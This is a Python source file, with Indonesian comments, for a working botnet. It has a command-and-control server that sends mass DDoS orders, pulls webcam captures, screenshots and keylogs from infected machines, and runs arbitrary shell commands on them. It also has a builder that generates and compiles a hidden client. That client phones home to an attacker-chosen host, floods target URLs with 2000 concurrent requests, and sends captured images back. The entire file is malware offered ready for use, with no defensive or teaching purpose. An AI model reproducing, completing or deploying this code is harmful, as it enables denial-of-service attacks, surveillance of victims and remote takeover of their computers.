import socket, subprocess, cv2, pickle, struct, time, os, datetime, threading, re, sys, signal, shutil, platform
import asyncio
import aiohttp

# Penyimpanan Bot Online
all_bots = {} 
lock = threading.Lock()
server_socket = None
is_running_anim = False

def signal_handler(sig, frame):
    print("\n\n\033[91m[!] Menutup server dan membersihkan port...\033[0m")
    if server_socket: server_socket.close()
    sys.exit(0)

signal.signal(signal.SIGINT, signal_handler)

# --- ANIMASI TOOLKIT ---
def loading_animation(text):
    chars = "/—\\|"
    idx = 0
    while is_running_anim:
        sys.stdout.write(f"\r\033[96m{text} {chars[idx % len(chars)]}\033[0m")
        sys.stdout.flush()
        idx += 1
        time.sleep(0.1)

def start_anim(text):
    global is_running_anim
    is_running_anim = True
    threading.Thread(target=loading_animation, args=(text,), daemon=True).start()

def stop_anim():
    global is_running_anim
    is_running_anim = False
    sys.stdout.write("\r" + " " * 60 + "\r")
    sys.stdout.flush()

# --- FUNGSI PENERIMA DATA ---
def receive_large_data(conn, hostname, folder_name, filename):
    try:
        conn.settimeout(35)
        start_anim(f"[*] Menarik data dari {hostname}...")
        
        data_info = b""
        while len(data_info) < struct.calcsize("Q"):
            chunk = conn.recv(struct.calcsize("Q") - len(data_info))
            if not chunk: return
            data_info += chunk
        size = struct.unpack("Q", data_info)[0]
        
        data = b""
        while len(data) < size:
            packet = conn.recv(max(1, min(4096, size - len(data))))
            if not packet: break
            data += packet
        
        stop_anim()
        if not os.path.exists(folder_name): os.makedirs(folder_name)
        filepath = os.path.join(folder_name, filename)
        
        if filename.endswith(".jpg"):
            img_payload = pickle.loads(data)
            frame = cv2.imdecode(img_payload, cv2.IMREAD_COLOR)
            if frame is not None:
                cv2.imwrite(filepath, frame)
                print(f"\033[92m[ SUCCESS ] Gambar disimpan: {filepath}\033[0m")
        else:
            with open(filepath, "wb") as f: f.write(data)
            print(f"\033[92m[ SUCCESS ] File disimpan: {filepath}\033[0m")
        
        conn.settimeout(None)
    except Exception as e: 
        stop_anim()
        print(f"\n\033[91m[!] Error: {e}\033[0m")
        conn.settimeout(None)

# --- SERVER CORE ---
def accept_connections(s):
    idx = 1
    while True:
        try:
            conn, addr = s.accept()
            conn.send(b"get_name") 
            name = conn.recv(1024).decode(errors='ignore').strip()
            if not name: name = f"Bot_{addr[0]}"
            with lock:
                all_bots[idx] = {"conn": conn, "addr": addr, "hostname": name}
                print(f"\n\033[94m[+] Bot Masuk Jaringan: {name} [ID: {idx}]\033[0m")
                print("\033[93mMain Menu (list/dos/stop_dos/ID/exit)> \033[0m", end="", flush=True)
            idx += 1
        except: break

def run_server():
    global server_socket
    os.system('cls' if os.name == 'nt' else 'clear')
    print("\033[95m" + "="*50)
    print("                B O T N E T   M A S T E R")
    print("      [ No-IP & Multi-Platform Support Ready ]")
    print("="*50 + "\033[0m")
    
    use_tor = input("Gunakan Tor (y/n)? ").lower() == 'y'
    port = 9050 if use_tor else int(input("Masukkan Port Listen: "))
    
    try:
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_socket.bind(("0.0.0.0", port))
        server_socket.listen(100)
        threading.Thread(target=accept_connections, args=(server_socket,), daemon=True).start()
        
        print(f"\n\033[92m[*] Server aktif di port {port}. Menunggu koneksi...\033[0m")

        while True:
            choice = input("\n\033[93mMain Menu> \033[0m").strip().lower()
            
            if choice == 'list':
                print("\n\033[96m--- DAFTAR BOT ONLINE ---")
                for k, v in all_bots.items():
                    print(f"[{k}] {v['hostname']} | {v['addr'][0]}")
                print("-------------------------\033[0m")
            
            elif choice == 'dos':
                target = input("Masukkan URL Target DDoS (Massal): ").strip()
                if not target.startswith("http"): 
                    print("\033[91m[!] Error: URL harus diawali http:// atau https://\033[0m")
                    continue
                start_anim(f"[*] Mengirim perintah DDoS ke {len(all_bots)} bot...")
                time.sleep(1)
                with lock:
                    for tid in list(all_bots.keys()):
                        try: all_bots[tid]['conn'].send(f"dos {target}".encode())
                        except: all_bots.pop(tid)
                stop_anim()
                print(f"\033[92m[ SUCCESS ] Serangan massal ke {target} dimulai!\033[0m")

            elif choice == 'stop_dos':
                with lock:
                    for tid in list(all_bots.keys()):
                        try: all_bots[tid]['conn'].send(b"stop_dos")
                        except: all_bots.pop(tid)
                print("\033[92m[ STOPPED ] Instruksi berhenti dikirim.\033[0m")

            elif choice.isdigit() and int(choice) in all_bots:
                tid = int(choice); bot_name = all_bots[tid]['hostname']
                print(f"\n\033[95m--- KONTROL BOT: {bot_name} ---")
                print("\033[96mCmd: cd, dos, stop_dos, webcam, screen, keylog_start/dump, kill, back\033[0m")
                while True:
                    cmd = input(f"\033[93mControl[{bot_name}]> \033[0m").strip()
                    if not cmd or cmd.lower() == 'back': break
                    
                    if cmd.lower() == 'dos':
                        t_spesifik = input(f"Masukkan URL Target (Hanya {bot_name}): ").strip()
                        if t_spesifik.startswith("http"):
                            all_bots[tid]['conn'].send(f"dos {t_spesifik}".encode())
                            print(f"\033[92m[ SUCCESS ] Serangan tunggal dimulai.\033[0m")
                        else: print("\033[91m[!] URL tidak valid.\033[0m")
                        continue

                    if not send_command(tid, cmd): break
            
            elif choice == 'exit': signal_handler(None, None)
    except Exception as e: print(f"\033[91m[!] Error: {e}\033[0m")

def send_command(tid, cmd):
    bot = all_bots[tid]
    try:
        bot["conn"].send(cmd.encode())
        if cmd.lower() == 'kill':
            with lock: all_bots.pop(tid); return False
        elif cmd.lower() in ['webcam', 'screen']:
            receive_large_data(bot["conn"], bot["hostname"], "outputs", f"{cmd}_{int(time.time())}.jpg")
        elif cmd.lower() == 'keylog_dump':
            log = bot["conn"].recv(65536).decode(errors='ignore')
            print(f"\n\033[96m--- KEYLOG DATA ---\n{log}\033[0m\n")
        else:
            resp = bot["conn"].recv(32768).decode(errors='ignore')
            print(f"\033[97m{resp}\033[0m")
        return True
    except:
        with lock: all_bots.pop(tid); return False

# --- BUILDER ---
def build_payload():
    print("\n\033[95m--- BOTNET BUILDER ---")
    print("1. Windows (.exe)")
    print("2. Linux (.elf / executable)")
    print("3. Android/Generic (.py)")
    p_type = input("Pilih Tipe Target: ")
    
    use_noip = input("Gunakan Hostname No-IP/Domain (y/n)? ").lower() == 'y'
    addr = input("Server IP atau Hostname (misal: javed.ddns.net): ").strip()
    port = input("Port (sesuai Port Forwarding): ").strip()
    name = input("Nama File Output: ")

    bot_code = f"""
import socket, subprocess, cv2, pickle, struct, time, os, threading, sys, shutil, asyncio, aiohttp
try: import pyautogui, numpy as np
except: pass

log = ""
stop_event = threading.Event()

async def send_request(session, url):
    while not stop_event.is_set():
        try:
            async with session.get(url, timeout=5) as response: pass
        except: await asyncio.sleep(1)

def run_dos_async(url):
    stop_event.clear()
    async def main():
        connector = aiohttp.TCPConnector(limit=None)
        async with aiohttp.ClientSession(connector=connector) as session:
            tasks = [send_request(session, url) for _ in range(2000)]
            await asyncio.gather(*tasks)
    try: asyncio.run(main())
    except: pass

def start_client():
    while True:
        try:
            # Resolving Hostname (Penting untuk No-IP)
            server_ip = socket.gethostbyname('{addr}')
            c = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            c.connect((server_ip, {port}))
            while True:
                data = c.recv(4096).decode('utf-8')
                if not data: break
                
                if data == "get_name":
                    c.send(socket.gethostname().encode())
                elif data.startswith("dos "):
                    url = data.split(" ", 1)[1]
                    threading.Thread(target=run_dos_async, args=(url,), daemon=True).start()
                elif data == "stop_dos":
                    stop_event.set()
                elif data.lower() == 'webcam':
                    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW) if os.name == 'nt' else cv2.VideoCapture(0)
                    time.sleep(2)
                    ret, frame = cap.read()
                    if ret:
                        _, img_enc = cv2.imencode('.jpg', frame)
                        d = pickle.dumps(img_enc); c.sendall(struct.pack('Q', len(d)) + d)
                    cap.release()
                elif data.lower() == 'screen':
                    try:
                        shot = pyautogui.screenshot()
                        f = cv2.cvtColor(np.array(shot), cv2.COLOR_RGB2BGR)
                        _, img_enc = cv2.imencode('.jpg', f)
                        d = pickle.dumps(img_enc); c.sendall(struct.pack('Q', len(d)) + d)
                    except: c.send(b"Error: Gagal mengambil screenshot")
                elif data.lower() == 'kill': os._exit(0)
                else:
                    proc = subprocess.Popen(data, shell=True, stdout=-1, stderr=-1, text=True)
                    o, e = proc.communicate(); c.send((o + e or "[*] Done").encode())
        except: 
            time.sleep(20) # Tunggu 20 detik sebelum mencoba reconnect jika No-IP update

if __name__ == "__main__": start_client()
"""
    with open("temp.py", "w", encoding="utf-8") as f: f.write(bot_code)
    
    # Proses Kompilasi
    try:
        if p_type == "1": # Windows
            os.system(f"pyinstaller --onefile --noconsole --name {name} temp.py")
        elif p_type == "2": # Linux
            os.system(f"pyinstaller --onefile --name {name} temp.py")
        else: # Python Only
            shutil.move("temp.py", f"{name}.py")
        print(f"\n\033[92m[ SUCCESS ] Payload '{name}' berhasil dibuat!\033[0m")
    except Exception as e:
        print(f"\n\033[91m[!] Error Kompilasi: {{e}}\nPastikan PyInstaller sudah terinstall (pip install pyinstaller)\033[0m")

if __name__ == "__main__":
    opt = input("1. Jalankan Server | 2. Builder Payload: ")
    if opt == "1": run_server()
    else: build_payload()